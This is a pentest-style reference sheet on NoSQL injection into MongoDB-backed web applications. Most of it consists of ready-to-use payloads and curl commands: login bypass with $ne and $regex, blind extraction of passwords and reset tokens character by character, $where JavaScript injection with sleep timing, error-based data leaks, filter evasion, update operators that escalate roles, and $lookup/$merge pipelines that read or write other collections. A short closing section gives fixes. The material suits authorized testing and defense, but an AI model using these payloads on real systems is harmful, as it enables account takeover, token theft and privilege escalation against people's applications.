---
title: NoSQL injection — Reference
brand: NoSQL <span>injection</span>
tagline: NoSQL injection reference · MongoDB operators, JavaScript and pipelines
sub: The query is a document. Whoever chooses its shape chooses what it asks
---
A practical reference for **injection into MongoDB queries** from a web application. Every
payload here was checked on MongoDB 8.0 behind PHP 8.3; where other stacks behave
differently, it says so. Use only on systems you are authorized to test.

# Workflow

```
1. Is it MongoDB? (24-character hexadecimal ids, {"$oid": ...}, errors that say Mongo, BSON or "Cast to")
2. Find what reaches a query: sign-ins, searches, filters in the address, tokens, codes, sorting, profile updates.
3. Send a condition where a text is expected: {"$ne": null} in JSON, field[$ne]=x in a form or in the address.
4. Send a quote. A JavaScript error means $where; a JSON error means the query is written as text.
5. No difference to see? Count results, compare status codes, then measure time.
6. Once a question can be answered with yes or no, script it: length first, then one character at a time.
```

# Conditions instead of values {#operators}

A filter such as `{"category": "garden"}` asks for an exact value. If the application lets
the visitor supply an **object** where it expects a text, the visitor writes the condition.

| Sent | The filter becomes | Matches |
|---|---|---|
| `{"$ne": "x"}` | `{"category": {"$ne": "x"}}` | everything not called x, and documents without the field |
| `{"$gt": ""}` | `{"category": {"$gt": ""}}` | every text that is not empty |
| `{"$regex": "^back"}` | `{"category": {"$regex": "^back"}}` | texts that start with back |
| `{"$in": ["a", "b"]}` | `{"category": {"$in": ["a", "b"]}}` | either of the two |
| `{"$nin": ["a"]}` | `{"category": {"$nin": ["a"]}}` | anything but a |
| `{"$exists": true}` | `{"category": {"$exists": true}}` | documents that have the field |

How an object gets through depends on what reads the request:

```
# JSON body: objects travel as they are
{"category": {"$ne": "x"}}

# a form or the address, where the framework builds structures from brackets
category[$ne]=x
category[$in][]=a&category[$in][]=b

# from a shell: -g stops curl from reading the brackets itself
curl -s -g 'http://target/catalogue?category[$ne]=x'
curl -s http://target/login -d 'username=admin' -d 'password[$ne]=x'
```

| Stack | Brackets in a form | Brackets in the address | JSON |
|---|:---:|:---:|:---:|
| PHP, Rails, Sinatra | yes | yes | yes |
| Express 4 | yes, with `extended: true` | yes | yes |
| Express 5 | only with `extended: true` | no | yes |
| Flask, FastAPI, Django, Fastify | no | no | yes |

> If brackets do nothing, send JSON even when the page has an ordinary form: many endpoints read both. And the other way round.

# Signing in without the password {#sign-in}

```
# the classic: the user is known
{"username": "admin", "password": {"$ne": null}}
username=admin&password[$ne]=x

# every one of these does the same job when $ne is refused
{"$gt": ""}    {"$gte": ""}    {"$lt": "~"}    {"$regex": ""}    {"$exists": true}
{"$nin": []}   {"$not": {"$eq": "x"}}    {"$type": "string"}
```

It only works when the **database** compares the password. If the application fetches the
account and compares a hash itself, the operator on the password does nothing (often a 500),
but an operator on the **username** still chooses the account, and other fields of the
request may reach other queries.

# Which account {#which-account}

`findOne` returns the first match, usually the oldest account. To reach another one:

```
# by name
{"username": {"$regex": "^adm"}, "password": {"$ne": null}}
{"username": {"$in": ["admin", "administrator", "root"]}, "password": {"$ne": null}}

# walk them all: leave out the ones already seen
{"username": {"$nin": ["guest"]}, "password": {"$ne": null}}
{"username": {"$nin": ["guest", "ana"]}, "password": {"$ne": null}}

# or the next one in alphabetical order
{"username": {"$gt": "ana"}, "password": {"$ne": null}}
```

A list of passwords fits in one request, which sidesteps a limit on attempts:
`{"username": "admin", "password": {"$in": ["123456", "admin", "letmein"]}}`.

# Reading a value with yes and no {#blind}

Any page that answers differently for "found" and "not found" reads a field one character at
a time. Tokens, codes and API keys are the usual targets: they are compared in the database
even where passwords are not.

```
# is there a valid token that starts with a?
GET /reset?token[$regex]=^a
{"token": {"$regex": "^a"}}

# length, then a range, then the character
{"$regex": "^.{20}$"}      {"$regex": "^[0-7]"}      {"$regex": "^3"}

# without $regex: compare alphabetically
{"$gte": "m"}
```

> Read the token on a request that only **looks** at it. A request that uses it (`POST /reset` with `{"$ne": null}`) changes a real password, for whoever has a token pending.

Escape what you read before putting it back into a pattern (`.`, `+`, `$`, `{`). A request
**without** the field is worth trying too: code that then looks for `{"token": null}` finds
every document that has no token.

# JavaScript: $where {#javascript}

`$where` runs a line of JavaScript on each document, with the document as `this`. When the
application pastes input into that line, the input is code.

```
# the application runs:  this.tool == 'INPUT'
x' || '1'=='1
x'; return true; var z='
x' || this.role=='admin' || '1'=='2

# a null byte cuts off whatever follows; // and /* do not work here
x' || 1==1%00

# questions about the document
admin' && this.password.length==8 && '1'=='1
admin' && this.password[0]=='a' && '1'=='1
admin' && Object.keys(this).length==5 && '1'=='1
```

A lone quote that produces an error where `\'` does not is the sign. Inside `$where` there
is no `db`, no files and no network: it reads the current document and nothing else.

# Nothing to see: time {#time}

`sleep(ms)` exists inside `$where`. Put the question in front of it.

```
<known user>' && sleep(2000) && '1'=='1
<known user>' && this.password[0]=='a' && sleep(2000) && '1'=='1
<known user>' && this.password.charCodeAt(0) > 109 && sleep(500) && '1'=='1
```

Fix the document first (`this.number == 'M-0001' && ...`): the sleep runs once for every
document the condition reaches, and a collection of a thousand accounts hangs the page.
With `charCodeAt(n) > m` a character costs seven requests. Verify the whole value with one
last request (`this.field == '...'`): one slow answer on a busy server flips a bit.

# The body is the filter {#whole-body}

Some code passes the whole request to the database: `find(body)`. Then the visitor can add
keys, and `$where` at the top level turns a sign-in into an oracle about the account.

```
{"username": "admin", "password": {"$ne": null}, "$where": "false"}     -> refused
{"username": "admin", "password": {"$ne": null}, "$where": "true"}      -> accepted

# the names of the fields, then any value
"$where": "Object.keys(this).join(',').charCodeAt(0) > 96"
"$where": "this.resetToken.charCodeAt(0) > 96"

# without JavaScript: choose the account by a field, or ask whether a field exists
{"$or": [{"role": "admin"}, {"isAdmin": true}], "password": {"$ne": null}}
{"username": "admin", "password": {"$ne": null}, "resetToken": {"$exists": true}}
```

`$where` only works at the top level of a filter, never inside a field. If the application
picks the fields one by one, added keys are ignored.

# Errors that quote data {#errors}

When the page shows the database's error, one request is enough.

```
# JavaScript: fail on purpose, with the document in the message
{"$where": "throw new Error(JSON.stringify(this))"}
x'; throw new Error(JSON.stringify(this)); var z='
{"$where": "if (this.role == 'admin') throw new Error(JSON.stringify(this))"}

# no JavaScript: a conversion that fails quotes the value
{"$expr": {"$toInt": "$secret"}}
-> Failed to parse number 'the value' in $convert with no onError value

# the names of the fields, the same way
{"$expr": {"$toInt": {"$reduce": {"input": {"$objectToArray": "$$ROOT"}, "initialValue": "",
                                  "in": {"$concat": ["$$value", "$$this.k", ","]}}}}}
```

# The query is written as text {#json-text}

Some code builds the filter as a string: `'{"user":"' + u + '","pin":"' + p + '"}'`. Objects
are not needed, a double quote is.

```
# a lone " breaks it: that is the test
pin=","pin":{"$ne":""},"$comment":"

# the text becomes
{"user":"admin","pin":"","pin":{"$ne":""},"$comment":""}
```

A key that appears twice keeps its **last** value, and `$comment` accepts any text, so it
swallows the quote that is left over. The injection has to go in the last field that the
application writes, or it has to repeat every key that comes after it.

# When it is filtered {#filters}

| Blocked | Try |
|---|---|
| `$ne` | `{"$gt": ""}`, `{"$regex": ""}`, `{"$nin": []}` |
| A list of operator names | `{"$not": {"$eq": "x"}}`, `{"$type": "string"}`, `{"$lt": "~"}` |
| The `$` character in the request | `{"\u0024ne": null}` in JSON, `password[%24ne]=x` in a form |
| Objects in the password | an object in the username, or a request without the password field |
| Keys that start with `$`, after decoding | no operators; missing fields and `null` still work |

A check on the **text** of a request and a parser that reads the same request afterwards do
not see the same thing. Escapes (`\u0024`, `%24`) are resolved by the parser.

# Updates {#updates}

If an update document, or part of one, comes from the request, there are more operators than
the one the code checks.

```
{"$set": {"role": "admin"}}             the obvious one, and the one that gets blocked
{"$rename": {"phone": "role"}}          move a value I may write into a field I may not
{"$min": {"role": "admin"}}             sets the field when the new value sorts lower ($max: higher)
{"$push": {"roles": "admin"}}           when permissions are a list
{"$inc": {"balance": 1000}}             add
{"$unset": {"locked": ""}}              remove
[{"$set": {"email": "$password"}}]      a pipeline as the update: copy a hidden field into a visible one
```

A document without operators (`{"role": "admin"}`) is a **replacement** in some drivers and
an error in others. If the filter of the update is also yours, the change lands on somebody
else's document.

# Pipelines {#pipelines}

`find` stays in its collection. An aggregation pipeline does not have to.

```
# append another collection to the results
[{"$unionWith": "users"}]

# join another collection to one document (nothing has the field zq, so everything matches)
[{"$limit": 1}, {"$lookup": {"from": "users", "localField": "zq", "foreignField": "zq", "as": "u"}}]
[{"$limit": 1}, {"$lookup": {"from": "users", "pipeline": [], "as": "u"}}]

# a collection that does not exist gives no error: guess names and count the results
users  accounts  members  admins  sessions  tokens  secrets  config  settings

# writing, where it is allowed (never $out onto a collection that exists: it replaces it)
[{"$limit": 1}, {"$replaceWith": {"username": "zq", "role": "admin"}}, {"$merge": {"into": "users"}}]
```

Both stages stay inside the database they run in. Inside `$match`, `$where` is not allowed
(`$where is not allowed in this context`), but `$or`, `$regex` and `$expr` are.

# Reporting and fixing

Report what was read or changed, with the request that did it, not only that an operator was
accepted.

- **Types first.** A password, a token and an id are texts: reject anything that is not (`is_string`, a schema, `express-mongo-sanitize`). This one check stops most of the above.
- Build the filter from named fields. Never pass the request, or a string glued together, to `find`, `update` or `aggregate`.
- Do not use `$where` with input. If JavaScript is not needed at all, start the server with `--noscripting`.
- Compare secrets in the application, in constant time, and store passwords hashed.
- Updates: write an allow-list of fields and build `$set` yourself.
- Reports: the user chooses parameters, the code writes the stages. The database account behind a report should only be able to read what the report needs.
- Keep database errors in the log.
